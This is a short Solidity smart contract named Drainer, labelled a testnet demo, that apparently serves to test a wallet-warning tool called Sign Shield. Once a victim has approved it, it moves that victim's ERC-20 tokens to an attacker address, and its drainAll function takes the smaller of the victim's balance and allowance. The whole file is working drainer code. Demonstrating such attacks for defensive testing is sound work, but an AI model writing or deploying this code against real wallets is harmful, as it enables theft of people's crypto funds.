// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @title Drainer
/// @notice TESTNET DEMO ONLY. Shows what a drainer does once a victim approves it:
///         it pulls the victim's approved tokens to the attacker.
///         Intentionally left unverified on Etherscan so Sign Shield flags it.
contract Drainer {
    address public immutable attacker;

    event Drained(address indexed token, address indexed victim, uint256 amount);

    constructor(address attacker_) {
        attacker = attacker_;
    }

    modifier onlyAttacker() {
        require(msg.sender == attacker, "not attacker");
        _;
    }

    /// @notice Move `amount` of `token` from `victim` to the attacker.
    function drain(address token, address victim, uint256 amount) public onlyAttacker {
        require(IERC20(token).transferFrom(victim, attacker, amount), "transferFrom failed");
        emit Drained(token, victim, amount);
    }

    /// @notice Take everything the victim holds, up to what they approved.
    function drainAll(address token, address victim) external onlyAttacker returns (uint256 amount) {
        uint256 bal = IERC20(token).balanceOf(victim);
        uint256 allowed = IERC20(token).allowance(victim, address(this));
        amount = bal < allowed ? bal : allowed;
        require(amount > 0, "nothing approved");
        drain(token, victim, amount);
    }
}
